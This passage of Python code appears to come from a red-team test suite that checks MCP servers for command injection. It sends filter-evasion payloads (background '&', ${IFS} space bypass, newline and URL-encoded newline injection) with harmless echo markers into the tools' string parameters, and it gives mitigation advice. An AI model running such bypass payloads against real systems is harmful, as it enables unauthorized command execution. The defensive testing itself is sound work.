            "• Alternative separators: & instead of ;\n"
            "• IFS variable: ${IFS} instead of space\n"
            "• Newline injection: \\n to break into new command\n"
            "• Platform-specific syntax: Windows vs Linux\n"
            "• Unicode/encoding tricks: %0a for newline\n"
            "• Context switching: Breaking from strings or expressions\n\n"
            "'Polyglot' payloads are designed to work across multiple contexts/platforms, "
            "increasing the chance of successful exploitation regardless of the environment."
        ),
        technique=(
            "1. Create persistent MCP client session\n"
            "2. Initialize session and enumerate tools\n"
            "3. Craft advanced evasion payloads:\n"
            "   - '& echo RCE_WIN' (background operator, Windows/Linux)\n"
            "   - '${IFS}||${IFS}echo${IFS}RCE' (bypass space filters)\n"
            "   - 'test\\n/bin/echo RCE' (newline injection)\n"
            "   - 'test%0aecho RCE' (URL-encoded newline)\n"
            "   - 'test; python -c print(\"RCE\")' (Python injection)\n"
            "4. Send each payload and analyze results\n"
            "5. Check if filters can be bypassed"
        ),
        expected_behavior=(
            "SECURE behavior:\n"
            "• All payloads treated as literal strings\n"
            "• Comprehensive input validation (allowlist approach)\n"
            "• No special character interpretation\n"
            "• Works regardless of encoding or context\n\n"
            "VULNERABLE behavior:\n"
            "• Some evasion payloads execute successfully\n"
            "• Blocklist can be bypassed with alternatives\n"
            "• Markers appear in output without injection syntax\n"
            "• Different behavior on different platforms"
        )
    )

    try:
        from mcp import ClientSession
        from mcp.client.stdio import stdio_client
        from helpers.test_helpers import create_session
        
        server_params = create_session()
        
        async with stdio_client(server_params) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()
                
                # Step 1: Enumerate tools
                try:
                    tools_result = await session.list_tools()
                    tools = tools_result.tools if hasattr(tools_result, 'tools') else []
                except Exception as list_error:
                    outcome = f"tools/list failed: {str(list_error)[:150]}. Cannot test polyglot payloads."
                    redteam.add_finding(
                        title="Command Injection - Polyglot Evasion (List Failed)",
                        description="Cannot test evasion - tool listing failed.",
                        outcome=outcome
                    )
                    return
                
                if not tools:
                    outcome = "No tools exposed. Cannot test polyglot payloads."
                else:
                    # ── Shell-surface detection ────────────────────────────────
                    shell_indicators_pg = [
                        "exec", "execute", "run", "shell", "command", "cmd",
                        "system", "subprocess", "bash", "sh ", "process",
                        "script", "invoke", "spawn",
                    ]

                    def _has_shell_indicator_pg(tool) -> bool:
                        name = (tool.name or "").lower() if hasattr(tool, 'name') else ""
                        desc = (tool.description or "").lower() if hasattr(tool, 'description') else ""
                        return any(ind in name or ind in desc for ind in shell_indicators_pg)

                    shell_surface_tools_pg = [t for t in tools if _has_shell_indicator_pg(t)]
                    shell_surface_names_pg = [
                        t.name for t in shell_surface_tools_pg if hasattr(t, 'name')
                    ]

                    # Step 2: Define polyglot/evasion payloads (core techniques only)
                    evasion_payloads = [
                        # Payload, Description, Marker
                        ('test & echo RCE_AMP', "Background operator (&)", "RCE_AMP"),
                        ('test${IFS}||${IFS}echo${IFS}RCE_IFS', "IFS bypass (no spaces)", "RCE_IFS"),
                        ('test\n/bin/echo RCE_NEWLINE', "Newline injection", "RCE_NEWLINE"),
                        ('test%0aecho RCE_URLENCODE', "URL-encoded newline", "RCE_URLENCODE"),
                    ]
                    
                    # Step 3: Test tools with evasion payloads
                    evasion_results = []
                    successful_bypasses = []
                    max_tools_to_test = 3  # Limit to 3 tools
                    max_payloads_per_tool = 4  # Test 4 evasion techniques
                    
                    # Find suitable target tools
                    target_tools = []
                    for tool in tools[:10]:
                        tool_name = tool.name if hasattr(tool, 'name') else ""
                        input_schema = tool.inputSchema if hasattr(tool, 'inputSchema') else {}
                        
                        if hasattr(input_schema, '__dict__'):
                            input_schema = input_schema.__dict__
                        elif hasattr(input_schema, 'model_dump'):
                            input_schema = input_schema.model_dump()
                        
                        properties = input_schema.get('properties', {})
                        
                        for param_name, param_schema in properties.items():
                            if isinstance(param_schema, dict) and param_schema.get('type') == 'string':
                                target_tools.append((tool_name, param_name, properties, input_schema.get('required', [])))
                                break
                    
                    for tool_name, target_param, properties, required in target_tools[:max_tools_to_test]:
                        for idx, (payload, description, marker) in enumerate(evasion_payloads):
                            if idx >= max_payloads_per_tool:
                                break
                            args = {target_param: payload}
                            
                            # Fill other required fields
                            for req_field in required:
                                if req_field != target_param and req_field not in args:
                                    field_schema = properties.get(req_field, {})
                                    if isinstance(field_schema, dict):
                                        field_type = field_schema.get('type', 'string')
                                        if field_type == 'string':
                                            args[req_field] = "test"
                                        elif field_type in ['integer', 'number']:
                                            args[req_field] = 1
                                        elif field_type == 'boolean':
                                            args[req_field] = False
                                        elif field_type == 'array':
                                            args[req_field] = []
                                        elif field_type == 'object':
                                            args[req_field] = {}
                            
                            try:
                                result = await asyncio.wait_for(
                                    session.call_tool(tool_name, args),
                                    timeout=5.0
                                )
                                
                                # Extract result text
                                result_text = ""
                                if hasattr(result, 'content'):
                                    for content_item in result.content:
                                        if hasattr(content_item, 'text'):
                                            result_text += content_item.text
                                else:
                                    result_text = str(result)
                                
                                # Check for successful evasion
                                if marker in result_text:
                                    # Verify it's not just literal echo
                                    if payload not in result_text or (marker in result_text and len(result_text) < len(payload) + 50):
                                        evasion_results.append({
                                            "tool": tool_name,
                                            "payload": payload,
                                            "description": description,
                                            "status": "EVASION_SUCCESS",
                                            "risk": "CRITICAL",
                                            "detail": f"Filter bypassed! Marker '{marker}' detected",
                                            "output": result_text[:100]
                                        })
                                        
                                        successful_bypasses.append({
                                            "tool": tool_name,
                                            "technique": description,
                                            "payload": payload,
                                            "marker": marker
                                        })
                                        
                                        # Stop testing this tool once bypass found
                                        print(f"\n🚨 Filter bypass detected on {tool_name}! Moving to next tool.")
                                        break
                                    else:
                                        evasion_results.append({
                                            "tool": tool_name,
                                            "payload": payload,
                                            "description": description,
                                            "status": "LITERAL_ECHO",
                                            "risk": "SAFE",
                                            "detail": "Payload echoed literally",
                                            "output": result_text[:80]
                                        })
                                else:
                                    evasion_results.append({
                                        "tool": tool_name,
                                        "payload": payload,
                                        "description": description,
                                        "status": "NO_EXECUTION",
                                        "risk": "SAFE",
                                        "detail": "No marker detected",
                                        "output": result_text[:60]
                                    })
                            
                            except asyncio.TimeoutError:
                                evasion_results.append({
                                    "tool": tool_name,
                                    "payload": payload,
                                    "description": description,
                                    "status": "TIMEOUT",
                                    "risk": "VULNERABLE",
                                    "detail": "Timeout (possible execution)"
                                })
                            
                            except Exception as call_error:
                                evasion_results.append({
                                    "tool": tool_name,
                                    "payload": payload,
                                    "description": description,
                                    "status": "ERROR",
                                    "risk": "SAFE",
                                    "detail": f"Error: {str(call_error)[:50]}"
                                })
                    
                    # Compile outcome
                    results_summary = "\n".join(
                        f"    [{r['risk']:12}] {r['tool']:20} | {r['description']:30}\n"
                        f"                   {r['status']}: {r['detail']}"
                        for r in evasion_results[:20]
                    )
                    
                    if len(evasion_results) > 20:
                        results_summary += f"\n    ... and {len(evasion_results) - 20} more tests"
                    
                    if successful_bypasses:
                        bypass_details = "\n".join(
                            f"  🚨 TECHNIQUE: {b['technique']}\n"
                            f"     PAYLOAD: {b['payload']}\n"
                            f"     TOOL: {b['tool']}\n"
                            f"     MARKER: {b['marker']} detected\n"
                            for b in successful_bypasses
                        )
                        
                        outcome = (
                            f"🚨 CRITICAL: FILTER EVASION SUCCESSFUL! {len(successful_bypasses)} "
                            f"bypass technique(s) worked!\n\n"
                            f"Successful Bypasses:\n{bypass_details}\n\n"
                            f"Complete Test Results ({len(evasion_results)} tests):\n{results_summary}\n\n"
                            f"Security Impact:\n"
                            f"• BLOCKLIST FAILURE: Security filters can be bypassed\n"
                            f"• RCE STILL POSSIBLE: Even with basic protections\n"
                            f"• DEFENSE IN DEPTH BROKEN: Single-layer protection insufficient\n"
                            f"• PLATFORM-SPECIFIC EXPLOITS: Different payloads work on different systems\n\n"
                            f"This confirms that blocklist-based filtering is inadequate. Attackers will "
                            f"find alternative syntax to bypass character-based filters.\n\n"
                            f"Why Blocklists Fail:\n"
                            f"• Infinite variations of injection syntax\n"
                            f"• Platform-specific metacharacters\n"
                            f"• Encoding tricks (URL, Unicode, hex)\n"
                            f"• Context-dependent interpretation\n"
                            f"• New techniques constantly discovered\n\n"
                            f"Mitigation Required:\n"
                            f"1. ABANDON BLOCKLISTS - Use allowlists instead\n"
                            f"2. Never use shell=True with user input\n"
                            f"3. Use parameterized APIs (no shell at all)\n"
                            f"4. Validate input format strictly (e.g., only [a-zA-Z0-9_.-])\n"
                            f"5. Implement defense-in-depth (multiple layers)\n"
                            f"6. Use sandboxing and least privilege\n"
                            f"7. Consider safer alternatives to CLI tools\n"
                            f"8. Regular security audits and penetration testing"
                        )
                    else:
                        safe_count = sum(1 for r in evasion_results if r['risk'] == 'SAFE')

                        if not shell_surface_tools_pg:
                            outcome = (
                                f"✅ NO SHELL EXECUTION SURFACE — polyglot payloads have no execution path.\n\n"
                                f"Surface scan: {len(tools)} tools examined — none indicate shell execution.\n\n"
                                f"What this means:\n"
                                f"• Polyglot/evasion injection succeeds only when a tool passes\n"
                                f"  user input to a shell (os.system, subprocess shell=True, etc.).\n"
                                f"• Without such a path, encoding tricks like ${{IFS}}, %0a, or \\n\n"
                                f"  reach only the Python string parser, which ignores them.\n"
                                f"• The correct lesson here is NOT 'this server blocks evasion' —\n"
                                f"  it is 'this server never reaches a shell in the first place.'\n\n"
                                f"Probe results ({safe_count}/{len(evasion_results)} safe):\n{results_summary}\n\n"
                                f"Why evasion matters in a server that DOES have shell paths:\n"
                                f"  A naive blocklist might block ';' but miss '&', '${{IFS}}',\n"
                                f"  or '%0a'. Polyglot probes expose exactly that gap.\n\n"
                                f"Vulnerable pattern:\n"
                                f"  ❌ os.system(f'search {{query}}')  +  blocklist on ';'\n"
                                f"  Bypass: 'x & echo RCE_AMP'  (& not in blocklist)\n\n"
                                f"Correct fix: never interpolate user input into a shell string."
                            )
                        else:
                            outcome = (
                                f"✅ EVASION ATTEMPTS BLOCKED: {safe_count}/{len(evasion_results)} "
                                f"advanced payloads safely handled!\n\n"
                                f"CLI-surface tools found: {', '.join(shell_surface_names_pg)}\n\n"
                                f"Test Results:\n{results_summary}\n\n"
                                f"The server has shell-wrapping tools but defends against evasion:\n"
                                f"• Background operator (&) treated as literal\n"
                                f"• IFS variable substitution not processed\n"
                                f"• Newline / URL-encoded newline blocked\n"
                                f"• Likely uses allowlist validation or shell=False everywhere\n\n"
                                f"Note: blocklists are brittle. Verify with shell=False / parameterised\n"
                                f"calls rather than character filtering."
                            )

    except Exception as e:
        import traceback
        outcome = f"Exception during polyglot testing: {type(e).__name__}: {str(e)[:200]}\n{traceback.format_exc()[:500]}"

    redteam.add_finding(
        title="Command Injection - Polyglot & Evasion Payloads",
        description="Test advanced filter bypass techniques using polyglot and platform-specific payloads.",
        outcome=outcome
    )
